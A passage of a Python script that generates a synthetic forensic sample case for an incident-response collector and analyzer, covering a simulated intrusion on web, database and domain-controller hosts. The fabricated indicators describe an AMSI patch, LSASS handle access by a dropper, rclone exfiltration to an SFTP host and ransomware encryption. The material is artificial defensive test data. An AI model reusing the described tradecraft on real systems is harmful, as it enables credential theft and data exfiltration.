            "not_read": [{"pid": 612, "name": "lsass.exe", "path": w + "lsass.exe", "state": "skipped", "detail": "LSASS: its memory map and threads are never read"},
                         {"pid": 540, "name": "csrss.exe", "path": w + "csrss.exe", "state": "denied", "detail": "Access is denied (error 5)"}],
            "processes": [proc(700, "explorer.exe", "C:\\Windows\\explorer.exe", "2026-05-02T08:00:00Z"),
                          proc(2104, "powershell.exe", w + "WindowsPowerShell\\v1.0\\powershell.exe", "2026-05-02T09:12:00Z",
                               [region("0x7ff9a1200000", 393216, "execute/read"), region("0x7ff9a1300000", 65536)]),
                          proc(3320, "svchost.exe", "C:\\Users\\Public\\svchost.exe", "2026-05-02T09:12:30Z", [region("0x1f0000", 262144)],
                               [{"tid": 3388, "start": "0x1f0040", "region": "0x1f0000", "size": 262144, "type": "private",
                                 "protect": "execute/read/write", "executable": True}], 3)],
            "modules": [{"path": "C:\\Users\\Public\\svchost.exe", "on_disk": True, "pids": [3320]},
                        {"path": "C:\\Windows\\Microsoft.NET\\Framework64\\v4.0.30319\\clr.dll", "on_disk": True, "pids": [2104]},
                        {"path": w + "ntdll.dll", "on_disk": True, "pids": [700, 2104, 3320]}],
            "lsass": {"pid": 612, "state": "read", "detail": "48210 open handles on the host",
                      "holders": [{"pid": 540, "count": 1, "access": ["0x1fffff"], "name": "csrss.exe", "path": w + "csrss.exe"},
                                  {"pid": 3320, "count": 1, "access": ["0x1010"], "name": "svchost.exe", "path": "C:\\Users\\Public\\svchost.exe"}]},
            "debug_privilege": True}


def process_memory(host: str) -> dict:
    """What reading process memory showed, as collector 2.15 writes it: checks and hashes, never contents."""
    w = "C:\\Windows\\System32\\"

    def proc(pid, name, path, created, loaded, regions=(), starts=(), changed=()):
        return {"pid": pid, "name": name, "path": path, "created": at(host, created), "complete": True,
                "main": {"state": "its own file", "address": "0x7ff6a0000000", "holds": path, "starts_like": ""},
                "error": "", "regions_unread": 0, "starts_total": len(starts), "files_unnamed": 0, "regions_total": len(regions), "regions_looked_at": len(regions), "regions": list(regions), "thread_starts": list(starts), "files_loaded": loaded,
                "files_compared": loaded, "files_late": 0, "files_in_part": 0, "changed": list(changed), "reads_refused": 0, "threads_unread": 0}

    def region(base, size, like, protect="execute/read/write"):
        return {"base": base, "size": size, "type": "private", "protect": protect, "starts_like": like, "header_at": "", "read": min(size, 1048576),
                "sha256": hashlib.sha256(f"afa-sample-{base}".encode()).hexdigest()}
    amsi = {"path": w + "amsi.dll", "base": "0x7ff99c200000", "main": False, "header": "same", "header_differs": [], "pages_changed": 1, "pages_compared": 1, "bytes_changed": 6,
            "longest": 6, "changes": 1, "described": 1, "unreadable": 0, "windows_own": None, "runs": [{"rva": "0x3860", "address": "0x7ff99c203860", "length": 6, "bytes": 6, "function": "AmsiScanBuffer", "jumps_to": "", "jumps_to_file": ""}],
            "threads": [], "runnable_data": [], "complete": True, "note": ""}
    return {"asked_seconds": 300, "seconds": 11.2, "complete": True, "read_at": at(host, "2026-05-02T10:29:48Z"), "processes_listed": 5, "processes_read": 4,
            "not_read": [{"pid": 540, "name": "csrss.exe", "path": w + "csrss.exe", "state": "denied", "detail": "not read by the live memory tier either: Access is denied (error 5)"}],
            "processes": [proc(700, "explorer.exe", "C:\\Windows\\explorer.exe", "2026-05-02T08:00:00Z", 212),
                          proc(2104, "powershell.exe", w + "WindowsPowerShell\\v1.0\\powershell.exe", "2026-05-02T09:12:00Z", 96,
                               [region("0x7ff9a1200000", 393216, "other", "execute/read"), region("0x7ff9a1300000", 65536, "other")], changed=[amsi]),
                          proc(3320, "svchost.exe", "C:\\Users\\Public\\svchost.exe", "2026-05-02T09:12:30Z", 41, [region("0x1f0000", 262144, "program file, first mark erased")],
                               [{"tid": 3388, "start": "0x1f0040", "state": "read", "looks": "code", "reads_process_block": True, "jumps_to": "", "jumps_to_file": ""}]),
                          {**proc(612, "lsass.exe", w + "lsass.exe", "2026-05-02T08:00:00Z", 4), "code_only": True, "reads_withheld": 0, "listed_whole": True, "left_out": [],
                           "loaded_files": [{"path": w + f, "signature": "Valid", "signer": "CN=Microsoft Windows", "microsoft": True} for f in ("kerberos.dll", "lsass.exe", "lsasrv.dll", "ntdll.dll")]}],
            "files_not_compared": [], "totals": {"reads": 402, "reads_refused": 0, "reads_left_alone": 0, "bytes_read": 2424832, "code_pages_asked": 18400, "code_pages_compared": 9,
                                                 "pages_not_resident": 0, "files_on_disk": 236}}


def volatile(host: str) -> dict:
    """What a reboot erases, as collector 2.15 writes it: read first, and every list agrees here."""
    def driver(base, name):
        path = f"C:\\Windows\\System32\\drivers\\{name}"
        return {"base": base, "raw": f"\\SystemRoot\\System32\\drivers\\{name}", "path": path, "on_disk": not name.startswith("dump_"), "signature": "" if name.startswith("dump_") else "Valid",
                "signer": "CN=Microsoft Windows, O=Microsoft Corporation", "microsoft": True}
    return {"read_order": [{"what": w, "at": at(host, f"2026-05-02T10:29:{s:02d}Z")} for w, s in (("TCP connections", 1), ("UDP endpoints", 1), ("addresses of the local network", 2), ("named pipes", 2), ("lists of processes and threads, compared", 6), ("loaded drivers", 6))],
            "udp": [{"local": "0.0.0.0:123", "pid": 1188, "process": "svchost.exe"}, {"local": "192.0.2.11:137", "pid": 4, "process": "System"}],
            "neighbors": [{"ip": HOST_IP["DB-02"], "mac": "00-00-5E-00-53-12", "state": "Reachable", "interface": "Ethernet"}, {"ip": HOST_IP["DC-01"], "mac": "00-00-5E-00-53-13", "state": "Stale", "interface": "Ethernet"}],
            "pipes": ["lsass", "ntsvcs", "spoolss"], "smb_sessions": [], "smb_open_files": [],
            "logon_sessions": [{"user": "WEB-01\\jdoe", "logon_type": "2", "logon_id": "0x1a2b3", "auth_package": "Negotiate", "created": at(host, "2026-05-02T08:00:05Z")}],
            "program_files": [], "program_files_checked": 4, "program_files_skipped": 1, "drivers": [driver("0xfffff80210000000", "disk.sys"), driver("0xfffff80210050000", "storahci.sys"), driver("0xfffff80210100000", "tcpip.sys"), driver("0xfffff80210200000", "dump_storahci.sys")],
            "lists": {"processes_listed": 5, "threads_listed": 61, "asked_up_to": 12288, "highest_listed": 4096, "control_asked": 54, "control_answered": 54, "refused_threads": 0, "threads_not_listed_for": 0, "threads_found": 0, "wmi_compared": True, "complete": True, "seconds": 2.1, "processes": [], "threads": [], "not_in_wmi": []}}


def journal(host: str) -> tuple[list, dict]:
    """The change journal of C:, as collector 2.14 and later save it: the raw records, the folder list, and a row for each drive. On DB-02 it was left out
    at the first collection, and examples/sample-velociraptor brings it."""
    from synthetic_files import build_usn
    if host == "DB-02":
        return [], {}
    top, users, public, temp = (5, 5), (40, 1), (41, 1), (44, 1)
    folders = [("Users", users, top), ("Public", public, users), ("Windows", (43, 1), top), ("Temp", temp, (43, 1)), ("jdoe", (45, 1), users), ("Downloads", (46, 1), (45, 1))]
    rows, n = [], 0

    def add(ts, name, ref, parent, *reason):
        nonlocal n
        n += 1
        rows.append({"ts": at(host, ts), "name": name, "ref": (ref, 1), "parent": parent, "reason": reason, "usn": 81920 + 96 * n})
    for d, day in enumerate(("04-29", "04-30", "05-01", "05-02")):      # everyday work: Windows' own temporary files
        for h in range(0, 24 if day != "05-02" else 9, 3):
            name = f"tmp{d}{h:02d}.tmp"
            add(f"2026-{day}T{h:02d}:12:00Z", name, 900 + d * 24 + h, temp, "create", "close")
            add(f"2026-{day}T{h:02d}:12:04Z", name, 900 + d * 24 + h, temp, "delete", "close")
    if host == "WEB-01":                                   # the download and the dropper of this case, as the disk saw them
        add("2026-05-02T09:09:58Z", "svchost.exe.crdownload", 2001, (46, 1), "create", "close")
        add("2026-05-02T09:10:00Z", "svchost.exe.crdownload", 2001, (46, 1), "old")
        add("2026-05-02T09:10:00Z", "svchost.exe", 2001, (46, 1), "new", "close")
        add("2026-05-02T09:10:05Z", "svchost.exe", 2002, public, "create", "extend", "close")
    add("2026-05-02T10:12:00Z", "tmp399.tmp", 1999, temp, "create", "close")
    add("2026-05-02T10:12:04Z", "tmp399.tmp", 1999, temp, "delete", "close")
    data = build_usn(rows)
    row = {"drive": "C:", "state": "read", "detail": "", "file": "UsnJrnl_C.bin", "folders_file": "Folders_C.bin", "journal_id": "0x01dcb9a5f0c1d2e3", "first_usn": 81920, "start_usn": 81920,
           "next_usn": 81920 + 96 * (n + 1), "reached_usn": 81920 + 96 * (n + 1), "max_size": 33554432, "bytes": len(data)}
    return [row], {"UsnJrnl_C.bin": data, "Folders_C.bin": build_usn([{"name": a, "ref": b, "parent": c, "folder": True} for a, b, c in folders])}


def lsass_guard(host: str) -> dict:
    """How LSASS was protected, as collector 2.15 and later write it."""
    cur, nt = "HKLM\\SYSTEM\\CurrentControlSet\\Control\\", "HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\"
    wer = "HKLM\\SOFTWARE\\Microsoft\\Windows\\Windows Error Reporting\\LocalDumps"
    keys = [(cur + "Lsa", {"RunAsPPL": "1"} if host == "DC-01" else {}), (cur + "SecurityProviders\\WDigest", {})]
    readers = [{"path": DROPPER, "on_disk": True, "signature": "NotSigned", "signer": "", "microsoft": False}] if host == "WEB-01" else []
    return {"settings": [{"key": k, "state": "read", "values": v} for k, v in keys]
            + [{"key": k, "state": "absent", "values": {}} for k in (nt + "Image File Execution Options\\lsass.exe", nt + "SilentProcessExit\\lsass.exe", nt + "SilentProcessExit", wer, wer + "\\lsass.exe")],
            "asr_rules": [], "security_services_running": [], "readers": readers, "readers_left_out": 0}


def back_half(host: str) -> tuple[dict, dict, list, list]:
    """(json files, raw files, sources, profiles) that collector 2.9 adds for this host."""
    from synthetic_files import build_amcache, build_shimcache, build_srum
    prefetch = _src("prefetch", "C:\\Windows\\Prefetch", "read", 1, "EnablePrefetcher=3; SysMain service Running (Auto)")
    scan_ok = _src("file scan", "D:\\, C:\\Users, C:\\ProgramData", "read", 84211)
    if host == "DC-01":
        # a source a security product refused: recorded, and never read as clean
        return ({"file_scan.json": _scan(), "transfer_tools.json": []}, {},
                [prefetch, scan_ok, _src("amcache", "C:\\Windows\\appcompat\\Programs\\Amcache.hve", "denied", 0, "Access to the path is denied."),
                 _src("srum", "C:\\Windows\\System32\\sru\\SRUDB.dat", "read", 1, "", "file read")],
                [])
    apps = [{"path": "C:\\Program Files\\7-Zip\\7z.exe", "sha1": hashlib.sha1(b"7z").hexdigest(), "time": "2026-01-12T10:00:00Z",
             "size": 560640, "publisher": "igor pavlov", "product": "7-zip"},
            {"path": "C:\\Windows\\System32\\cmd.exe", "time": "2026-01-10T10:00:00Z", "size": 289792, "publisher": "microsoft corporation"}]
    vol = "\\Device\\HarddiskVolume3"
    quiet = [{"ts": f"2026-05-0{d}T{h:02d}:00:00Z", "app": f"{vol}\\Windows\\System32\\svchost.exe", "sid": "S-1-5-20",
              "sent": 180000 + 900 * h, "received": 950000} for d in (1, 2) for h in range(0, 10, 3)]
    srcs = [prefetch, scan_ok, _src("amcache", "C:\\Windows\\appcompat\\Programs\\Amcache.hve", method="file read"),
            _src("srum", "C:\\Windows\\System32\\sru\\SRUDB.dat", method="volume read",
                 detail="the file was locked by another process, so its clusters were read from the volume while it was in use"),
            _src("shimcache", "HKLM:\\SYSTEM\\CurrentControlSet\\Control\\Session Manager\\AppCompatCache", method="registry value")]
    if host == "WEB-01":
        srcs += [_src("process lists compared", "the system, WMI, and every number asked for", "read", 5), _src("loaded drivers", "EnumDeviceDrivers", "read", 3), _src("named pipes", "\\\\.\\pipe\\", "read", 3)]
    if host == "WEB-01":        # the one host where the live memory tier was asked for
        srcs += [_src("live memory", "running processes", "partial", 3, "3 of 5 processes, 6.4 s; no process's memory was read, only what is mapped in it; refused: csrss.exe (540)"),
                 _src("LSASS handles", "system handle table", "read", 2, "48210 open handles on the host"),
                 _src("process memory", "running processes", "partial", 4, "process memory was READ, never changed: 4 processes, 2.3 MiB in 402 reads, 11.2 s; in LSASS code and file headers only, never its data; refused: csrss.exe (540)")]
    if host != "DB-02":
        def own(rows, key):     # this host's own clock wrote these times
            return [{**r, key: at(host, r[key])} for r in rows]
        return ({"file_scan.json": _scan(), "transfer_tools.json": [], "live_memory.json": live_memory(host), "process_memory.json": process_memory(host), "volatile.json": volatile(host)},
                {"Amcache.hve": build_amcache(own(apps, "time")),
                 "SRUDB.dat": build_srum(own(quiet, "ts"), own([{"ts": q["ts"], "app": q["app"], "sid": q["sid"]} for q in quiet], "ts"), state=2)},
                srcs, [])
    # db-02, the ransomware back half: staged and sent from here, then encrypted
    tool = {"path": RCLONE, "sha1": RCLONE_SHA1, "time": "2026-05-02T09:58:20Z", "size": 61865984, "publisher": "", "product": "rclone"}
    net = quiet + [{"ts": "2026-05-02T10:10:00Z", "app": f"{vol}\\ProgramData\\sync\\svcsync.exe", "sid": SVC_SID, "sent": 2_914_000_000, "received": 9_100_000},
                   {"ts": "2026-05-02T10:18:00Z", "app": f"{vol}\\ProgramData\\sync\\svcsync.exe", "sid": SVC_SID, "sent": 1_371_000_000, "received": 4_200_000}]
    use = [{"ts": n["ts"], "app": n["app"], "sid": n["sid"], "read": n["sent"], "written": 4096} for n in net]
    minutes = [{"minute": f"2026-05-02T10:{m:02d}Z", "count": c} for m, c in ((20, 212), (21, 940), (22, 1033), (23, 871), (24, 148))]
    scan = _scan(
        archives=[{"path": "D:\\Backup\\old\\db-2025.zip", "name": "db-2025.zip", "size": 734003200, "created": "2025-12-31T22:00:00Z", "modified": "2025-12-31T22:14:00Z"},
                  *[{"path": f"C:\\ProgramData\\sync\\f.7z.00{i}", "name": f"f.7z.00{i}", "size": s, "created": f"2026-05-02T09:5{i}:10Z", "modified": f"2026-05-02T09:5{i}:58Z"}
                    for i, s in ((3, 2147483648), (4, 2130706432))]], archive_count=3,
        named=[{"path": RCLONE, "name": "svcsync.exe", "size": 61865984, "created": "2026-05-02T09:58:20Z", "modified": "2025-11-21T12:00:00Z", "sha1": "", "sha256": ""},
               {"path": "C:\\Program Files\\7-Zip\\7z.exe", "name": "7z.exe", "size": 560640, "created": "2026-01-12T10:00:00Z", "modified": "2025-11-01T00:00:00Z",
                "sha1": hashlib.sha1(b"7z").hexdigest().upper(), "sha256": hashlib.sha256(b"7z").hexdigest().upper()}][1:],
        appended_extensions=[{"extension": "k7sample", "count": 3204, "bytes": 18_730_000_000, "folders": 412, "first_modified": "2026-05-02T10:20:04Z",
                              "last_modified": "2026-05-02T10:24:31Z", "samples": ["D:\\Finance\\2026\\budget.xlsx.k7sample", "D:\\HR\\contracts.docx.k7sample"], "minutes": minutes}])
    scan["repeated_files"].insert(0, {"name": NOTE, "size": 214, "folders": 412, "first_created": "2026-05-02T10:20:05Z", "last_created": "2026-05-02T10:24:33Z",
                                      "sample": f"D:\\Finance\\{NOTE}", "sha256": hashlib.sha256(b"note").hexdigest().upper(),
                                      "text": "SYNTHETIC SAMPLE NOTE. This text stands in for a ransom note in the AFA sample case. No real group wrote it."})
    settings = [{"tool": "rclone", "kind": "config", "path": "C:\\ProgramData\\sync\\rclone.conf", "size": 164, "created": "2026-05-02T09:58:40Z",
                 "modified": "2026-05-02T09:58:40Z", "sha256": hashlib.sha256(b"conf").hexdigest().upper(), "encrypted": False, "lines": [], "line_count": 0, "error": "",
                 "remotes": [{"name": "store", "settings": {"type": "sftp", "host": "203.0.113.77", "user": "drop01"}, "secrets_present": ["pass"]}]}]
    return ({"file_scan.json": scan, "transfer_tools.json": settings},
            {"Amcache.hve": build_amcache(apps + [tool]), "SRUDB.dat": build_srum(net, use, state=2),
             "AppCompatCache.bin": build_shimcache([(RCLONE, "2025-11-21T12:00:00Z"), ("C:\\Program Files\\7-Zip\\7z.exe", "2025-11-01T00:00:00Z")])},
            srcs + [_src("transfer tool settings", "rclone, WinSCP and MEGAsync folders of each profile")],
            [{"sid": SVC_SID, "path": f"C:\\Users\\{ACCOUNT}"}])


def write_package(host: str, files: dict, dirname: str) -> None:
    pkg = OUT / dirname
    pkg.mkdir(parents=True, exist_ok=True)
    files = dict(files)
    files["events.json"] = with_record_ids(files["events.json"], host)
    files["coverage.json"] = build_coverage(host, files["events.json"], files.get("sysmon.json"))
    more, raw, sources, profiles = back_half(host)
    files.update(more)
    drives, copied = journal(host)
    files["journal.json"], raw = drives, {**raw, **copied}
    sources = sources + ([_src("change journal", d["drive"], d["state"], 1, d["detail"], "volume query") for d in drives] or [_src("change journal", "fixed drives", "skipped", 0, "-JournalSeconds 0")])
    sources += [_src("memory dump files", "files of 1 MiB or more, and by name", "read", 0, "6 of 6 files opened for their first bytes, 0.4 s; not reached: 0, could not be opened: 0, not on this disk as a whole (cloud files, container layers) and so not opened: 0")]
    files["coverage.json"]["sources"] = sources
    files["coverage.json"]["lsass_guard"] = lsass_guard(host)
    files["coverage.json"]["audit_policy"].append({"subcategory": "Kernel Object", "guid": "{0CCE921F-69AE-11D9-BED3-505054503030}", "setting": "No Auditing", "value": "0"})
    files["file_scan.json"]["dumps"] = {"candidates": 6, "opened": 6, "not_reached": 0, "failed": 0, "kept_elsewhere": 0, "list_full": 0, "places_refused": [], "found": []}
    os_cap, role = HOST_ROLE[host]
    entries = []
    for name, data in files.items():
        path = pkg / name
        path.write_text(json.dumps(data, indent=2))
        sha = hashlib.sha256(path.read_bytes()).hexdigest().upper()
        entries.append({"name": name, "sha256": sha, "count": len(data) if isinstance(data, list) else 1})
    raw_files = []
    (pkg / "raw").mkdir(exist_ok=True)
    for name, data in raw.items():
        (pkg / "raw" / name).write_bytes(data)
        sha = hashlib.sha256(data).hexdigest().upper()
        entries.append({"name": f"raw/{name}", "sha256": sha, "count": 0, "raw": True})
        raw_files.append({"name": f"raw/{name}", "sha256": sha, "source_sha256": sha, "size": len(data), "match": True, "error": "",
                          "exported_at": "2026-05-02T10:30:20Z", "note": "synthetic (examples/synthetic_files.py)",
                          "source": "change journal" if name.endswith("_C.bin") else {"Amcache.hve": "amcache", "SRUDB.dat": "srum"}.get(name, "shimcache"), "method": "volume query" if name.endswith("_C.bin") else "file read",
                          "path": {"Amcache.hve": "C:\\Windows\\appcompat\\Programs\\Amcache.hve",
                                   "SRUDB.dat": "C:\\Windows\\System32\\sru\\SRUDB.dat", "UsnJrnl_C.bin": "C:", "Folders_C.bin": "C: folder names"}.get(name, "HKLM\\...\\AppCompatCache")})
    manifest = {
        "case_id": "IR-2026-045", "operator": "T.Nelson", "collector_version": "2.17.0", "live_memory_sha256": "", "process_memory_sha256": "",
        "profile": "quick",
        "host": {"computer": host, "os": os_cap, "os_version": "10.0.20348",
                 "boot_time": at(host, "2026-05-01T22:00:00Z"), "current_user": "OPS\\ir-collector",
                 "collected_at": at(host, "2026-05-02T10:30:00Z"),
                 "time_source": CLOCK[host]["time_source"], "last_sync": CLOCK[host]["last_sync"],
                 "domain": DNS_DOMAIN, "domain_joined": True, "domain_role": role,
                 "netbios_domain": DOMAIN, "ips": [HOST_IP[host]], "profiles": profiles},
        # the reference clock's time (the collecting workstation), not the host's
        "collected_at": "2026-05-02T10:30:00Z",
        "clock": _clock(host),
        # who collected, from where: the collector's own session, set aside by the analyzer
        "collection": {"method": "winrm", "workstation": "OPS-WS-04", "workstation_ips": ["192.0.2.40"],
                       "account": "OPS\\ir-collector", "started_at": "2026-05-02T10:28:00Z" if host == "DB-02" else "2026-05-02T10:29:00Z",     # db-02 in a run of its own, without its change journal
                       "finished_at": "2026-05-02T10:30:40Z" if host == "DB-02" else "2026-05-02T10:31:00Z",
                       "parameters": {"profile": "quick", "case_id": "IR-2026-045", "days": FIRST_DAYS.get(host, (7, ""))[0],
                                      "max_events": 2000, "raw_logs": True, "throttle_limit": 16, "file_scan_seconds": 120, "journal_seconds": 0 if host == "DB-02" else 120,
                                      "live_memory_seconds": 120 if host == "WEB-01" else 0, "process_memory_seconds": 300 if host == "WEB-01" else 0}},
        "warnings": [], "channel_counts": {},
        "raw_logs": [], "raw_files": raw_files, "sources": sources,
        "raw_logs_staging": {"mode": "off", "target_path": "", "removed": None,
                             "note": "synthetic sample (examples/make_sample_case.py): no raw .evtx files; "
                                     "records are cited by their number in each host's own log"},
        "files": entries,
    }
    (pkg / "manifest.json").write_text(json.dumps(manifest, indent=2))


def main():
    for builder, dirname in ((web01, "web-01"), (db02, "db-02"), (dc01, "dc-01")):
        host, files = builder()
        write_package(host, files, dirname)
        print(f"wrote {dirname} ({host}) — {len(files) + 1} artifact files")
    print(f"sample case -> {OUT}")


if __name__ == "__main__":
    main()
